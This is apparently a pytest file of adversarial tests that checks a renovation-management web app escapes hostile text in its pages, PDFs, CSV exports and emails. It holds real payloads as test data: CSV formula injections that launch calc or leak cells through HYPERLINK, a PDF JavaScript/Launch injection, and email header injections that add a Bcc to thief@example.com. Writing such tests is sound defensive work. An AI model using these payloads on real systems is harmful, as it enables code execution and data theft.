"""P3QA-AINJ adversarial tests: hostile text in pages, PDFs, the CSV bundle and email.

Every free-text column a person, a CSV upload or a model can fill is seeded straight into the
database with a hostile payload (so input validation can't hide an output bug), then every page,
partial, PDF and bundle that shows it is fetched and checked.
"""

import csv
import io
import re
import zipfile
from collections.abc import Callable
from datetime import UTC, date, datetime
from decimal import Decimal
from typing import Any

import pytest
from fastapi.testclient import TestClient
from p3qa_ainj_support import (  # noqa: F401  (fixtures are used by name)
    CANARY,
    XSS,
    _fast_hashing,
    _fresh_reference_cache,
    app,
    assert_no_raw_markup,
    assign,
    client,
    csrf_of,
    factory,
    login_as,
    make_user,
    store,
    web_settings,
)
from qa_support import make_qa_unit  # tests/web
from sqlalchemy.orm import Session, sessionmaker

from reno_agents.config import Settings
from reno_agents.db.models import (
    Approval,
    CostEntry,
    Issue,
    Job,
    Outbox,
    PurchaseOrder,
    ScopeLine,
    StageEvent,
    Task,
    Unit,
)
from reno_agents.notify.outbox import queue_message
from reno_agents.notify.smtp import SmtpNotifier
from reno_agents.services.activity import log_activity
from reno_agents.web.bundle import safe_csv_cell

LoginAs = Callable[..., Any]
FORMULA_CELLS = [
    '=HYPERLINK("http://example.com/?leak="&A1,"x")',
    "+cmd|' /C calc'!A0",
    "-2+3+cmd|' /C calc'!A0",
    "@SUM(1+1)*cmd|' /C calc'!A0",
    "\t=1+1",
    "\r=1+1",
    "\ufeff=1+1",  # BOM first
    "\u200b=1+1",  # zero-width space first
    "\u2060@SUM(1)",  # word joiner first
    "\u202e=1+1",  # right-to-left override first
    "\u00a0=1+1",  # no-break space first
    "\u3000+1+1",  # ideographic space first
    "\uff1d1+1",  # fullwidth equals
    "\ufe62cmd|x!A1",  # small plus sign
    "\u22121+1",  # minus sign
    " \n=1+1",
]


def _seed_hostile_world(
    factory: sessionmaker[Session],  # noqa: F811
    pm_id: str,
    reviewer_id: str,
) -> dict[str, str]:
    """A unit in qa_review full of hostile text, plus a second in progress. Returns ids."""
    world = make_qa_unit(
        factory,
        code="U-XSS-1",
        label=XSS,
        summary=f"{XSS} {FORMULA_CELLS[0]}",
        description_of_trim=XSS,
        pm_user_id=pm_id,
    )
    ids = {"qa_unit": world.unit_id, "report": world.report_id, "po": world.po_id}
    with factory() as s:
        qa_unit = s.get(Unit, world.unit_id)
        assert qa_unit is not None
        po = s.get(PurchaseOrder, world.po_id)
        assert po is not None
        po.supplier = XSS
        for line in s.query(ScopeLine).filter(ScopeLine.unit_id == world.unit_id):
            line.procurement_note = XSS
            line.flags = [XSS]
            line.room = XSS
            line.task_code = FORMULA_CELLS[1]
            line.qty_unit = XSS[:30]
            s.add(
                CostEntry(
                    scope_line_id=line.id,
                    kind="materials",
                    amount=Decimal("1.00"),
                    invoice_ref=XSS,
                    entered_by=pm_id,
                )
            )
        for issue in s.query(Issue).filter(Issue.unit_id == world.unit_id):
            issue.description = XSS
            issue.room = XSS  # a legacy room that never went through normalize_room
        s.add(
            StageEvent(
                unit_id=world.unit_id,
                event="qa_run",
                from_stage="complete",
                to_stage="qa_review",
                actor_user_id=reviewer_id,
                note=XSS,
            )
        )
        log_activity(
            s, world.unit_id, actor_id=pm_id, action="po_delivery_set", detail={"supplier": XSS}
        )
        s.add(
            Job(
                kind="qa_unit",
                unit_id=world.unit_id,
                status="failed",
                payload={"note": XSS},
                error=XSS,
            )
        )
        s.add(
            Approval(
                unit_id=world.unit_id,
                kind="change_request",
                total=Decimal("99.00"),
                decision="pending",
                note=XSS,
                requested_by=pm_id,
            )
        )

        live = Unit(code="U-XSS-2", label=XSS, stage="in_progress", pm_user_id=pm_id)
        s.add(live)
        s.flush()
        line = ScopeLine(
            unit_id=live.id,
            tier="high",
            description=XSS,
            measured_qty=Decimal("1"),
            qty_unit="each",
            materials=Decimal("1"),
            labor=Decimal("1"),
            total=Decimal("2"),
            procurement_needed=True,
            procurement_note=XSS,
            included=True,
            status="approved",
            room=XSS,
        )
        s.add(line)
        s.flush()
        s.add(
            Task(
                unit_id=live.id,
                scope_line_id=line.id,
                trade=XSS[:40],
                hours=Decimal("4"),
                remaining_hours=Decimal("4"),
                status="blocked",
                planned_start=date(2026, 12, 1),
                planned_finish=date(2026, 12, 2),
            )
        )
        s.add(Outbox(to=["a@example.com"], subject=XSS, body=XSS, status="failed", last_error=XSS))
        s.commit()
        ids["live_unit"] = live.id
    return ids


def test_hostile_text_never_renders_as_markup_on_any_page(
    client: TestClient,  # noqa: F811
    login_as: LoginAs,  # noqa: F811
    make_user: Callable[..., Any],  # noqa: F811
    factory: sessionmaker[Session],  # noqa: F811
) -> None:
    pm = make_user("pm", display_name=XSS[:60])
    reviewer = make_user("qa_reviewer", display_name=XSS[:60])
    ids = _seed_hostile_world(factory, pm.id, reviewer.id)
    qa_unit, live_unit = ids["qa_unit"], ids["live_unit"]
    unit_pages = [
        "/units/{u}",
        "/units/{u}/issues",
        "/units/{u}/plan",
        "/units/{u}/tracking",
        "/units/{u}/qa",
        "/units/{u}/changes/new",
        "/units/{u}/_jobs",
        *(f"/units/{{u}}/_{name}" for name in (
            "media", "issues", "plan", "approvals", "roadmap", "pos", "budget", "timeline",
            "audit", "jobs",
        )),
    ]  # fmt: skip
    global_pages = [
        "/",
        "/?stage=qa_review",
        "/approvals",
        "/leasing",
        "/jobs?status=failed",
        "/upload",
        f"/upload?unit_id={qa_unit}",
        f"/units/{qa_unit}/pos/{ids['po']}",
        "/admin/users",
        "/admin/outbox",
        "/admin/reference",
        "/admin/settings",
    ]
    checked = 0
    for roles in (("admin",), ("pm",), ("asset_manager",), ("qa_reviewer",)):
        user = login_as(*roles)
        for unit_id in (qa_unit, live_unit):
            assign(factory, unit_id, user)  # so the pages render, not "Not found"
        for page in [p.format(u=u) for p in unit_pages for u in (qa_unit, live_unit)]:
            for headers in ({}, {"HX-Request": "true"}):
                resp = client.get(page, headers=headers)
                assert resp.status_code < 500, (roles, page, resp.status_code)
                assert_no_raw_markup(resp.text)
                checked += 1
        for page in global_pages:
            resp = client.get(page)
            assert resp.status_code < 500, (roles, page)
            assert_no_raw_markup(resp.text)
            checked += 1
    assert checked > 100
    # and the pm's own unit page really did show the escaped payload somewhere
    login_as("admin")
    page = client.get(f"/units/{qa_unit}").text
    assert "&lt;script&gt;alert(" in page or "&#34;&gt;&lt;script&gt;" in page


def test_hostile_text_in_pdfs_is_plain_text_with_no_active_pdf_objects(
    client: TestClient,  # noqa: F811
    login_as: LoginAs,  # noqa: F811
    make_user: Callable[..., Any],  # noqa: F811
    factory: sessionmaker[Session],  # noqa: F811
) -> None:
    pm = make_user("pm")
    reviewer = make_user("qa_reviewer")
    ids = _seed_hostile_world(factory, pm.id, reviewer.id)
    with factory() as s:
        po = s.get(PurchaseOrder, ids["po"])
        assert po is not None
        po.supplier = ") Tj /JavaScript (app.alert(1)) /OpenAction << /S /Launch /F (calc) >> ("
        s.commit()
    login_as("asset_manager")
    for url in (
        f"/units/{ids['qa_unit']}/qa/{ids['report']}/pdf",
        f"/units/{ids['qa_unit']}/pos/{ids['po']}/pdf",
    ):
        resp = client.get(url)
        assert resp.status_code == 200, url
        assert resp.headers["content-type"] == "application/pdf"
        data = resp.content
        for token in (b"/JavaScript", b"/OpenAction", b"/Launch", b"/URI", b"/EmbeddedFile"):
            # the strings are inside compressed text streams; the PDF itself has no such object
            assert re.search(rb"<<[^>]*" + re.escape(token), data) is None, (url, token)
        assert 'filename="' in resp.headers["content-disposition"]
        assert CANARY not in resp.headers["content-disposition"]


def test_bundle_csvs_neutralise_every_formula_variant(
    client: TestClient,  # noqa: F811
    login_as: LoginAs,  # noqa: F811
    make_user: Callable[..., Any],  # noqa: F811
    factory: sessionmaker[Session],  # noqa: F811
) -> None:
    pm = make_user("pm")
    world = make_qa_unit(factory, code="U-CSV-1", pm_user_id=pm.id)
    with factory() as s:
        lines = list(s.query(ScopeLine).filter(ScopeLine.unit_id == world.unit_id))
        for line, cell in zip(lines, FORMULA_CELLS, strict=False):
            line.description = cell
            line.task_code = cell
            line.primary_sku = cell
            line.room = cell
        po = s.get(PurchaseOrder, world.po_id)
        assert po is not None
        po.supplier = FORMULA_CELLS[-4]
        s.commit()
    login_as("asset_manager")
    resp = client.get(f"/units/{world.unit_id}/qa/{world.report_id}/bundle.zip")
    assert resp.status_code == 200
    with zipfile.ZipFile(io.BytesIO(resp.content)) as z:
        for name in ("approved-scope.csv", "purchase-orders.csv", "media-index.csv"):
            text = z.read(name).decode("utf-8")
            for row in csv.reader(io.StringIO(text)):
                for cell in row:
                    assert safe_csv_cell(cell) == cell or cell.startswith("'"), (name, cell)
                    stripped = cell.lstrip(" \u00a0\u3000\ufeff\u200b\u2060\u202e")
                    assert stripped[:1] not in {"=", "+", "@", "\t", "\r", "\uff1d", "\ufe62"}, (
                        name,
                        cell,
                    )


@pytest.mark.parametrize("cell", FORMULA_CELLS)
def test_safe_csv_cell_quotes_each_variant(cell: str) -> None:
    assert safe_csv_cell(cell).startswith("'")


def test_email_subject_and_recipient_cannot_inject_headers(
    factory: sessionmaker[Session],  # noqa: F811
) -> None:
    sent: list[Any] = []

    class FakeSmtp:
        def __init__(self, *_: object, **__: object) -> None: ...

        def send_message(self, msg: Any, from_addr: Any = None, to_addrs: Any = None) -> None:
            sent.append(msg)

        def starttls(self, **_: object) -> None: ...

        def quit(self) -> None: ...

        def close(self) -> None: ...

    settings = Settings(smtp_host="smtp.example.com", smtp_from="reno@example.com")
    notifier = SmtpNotifier(settings, smtp_class=FakeSmtp)
    subject = f"Unit X\r\nBcc: thief@example.com\r\n\r\n{CANARY}\u2028Reply-To: x@example.com"
    notifier.send(["pm@example.com"], subject, "body")
    (msg,) = sent
    raw = msg.as_string()
    assert "\nBcc:" not in raw and "\nReply-To:" not in raw
    assert msg["Bcc"] is None and msg["Reply-To"] is None
    for bad in (
        "pm@example.com\r\nBcc: thief@example.com",
        "pm@example.com, thief@example.com",
        "Pm <pm@example.com>",
        "pm@exa" + chr(0x2028) + "mple.com",
        "pm@example.com" + chr(0) + "x",
    ):
        with factory() as s, pytest.raises(ValueError):
            queue_message(s, [bad], "s", "b")


def test_outbox_subject_written_with_line_breaks_is_one_line(
    factory: sessionmaker[Session],  # noqa: F811
) -> None:
    with factory() as s:
        (row,) = queue_message(
            s, ["pm@example.com"], f"a\r\nBcc: thief@example.com\u0085{CANARY}", "body"
        )
        assert "\r" not in row.subject and "\n" not in row.subject and "\u0085" not in row.subject


def test_activity_and_report_dates_are_safe_even_when_strings(
    client: TestClient,  # noqa: F811
    login_as: LoginAs,  # noqa: F811
    factory: sessionmaker[Session],  # noqa: F811
) -> None:
    """The QA screen of a report whose stored JSON was tampered with (strings where numbers or
    dicts are expected, hostile keys) renders without a 500 or live markup."""
    world = make_qa_unit(factory, code="U-JSON-1")
    with factory() as s:
        from reno_agents.db.models import QaReport

        report = s.get(QaReport, world.report_id)
        assert report is not None
        report.line_verdicts = [
            XSS,
            {"line_id": XSS, "verdict": XSS, "note": XSS},
            {"line_id": world.lines["paint"], "verdict": XSS, "model_verdict": XSS, "note": 5},
        ]
        report.photo_results = [{"issue_id": XSS, "resolved_as_planned": XSS, "note": XSS}, 7]
        report.flags = [XSS]
        report.not_verifiable_line_ids = [XSS]
        report.created_at = datetime(2026, 11, 22, tzinfo=UTC)
        s.commit()
    login_as("qa_reviewer")
    resp = client.get(f"/units/{world.unit_id}/qa")
    assert resp.status_code < 500
    assert_no_raw_markup(resp.text)
    login_as("asset_manager")
    for url in (
        f"/units/{world.unit_id}/qa/{world.report_id}/pdf",
        f"/units/{world.unit_id}/qa/{world.report_id}/bundle.zip",
    ):
        assert client.get(url).status_code < 500, url
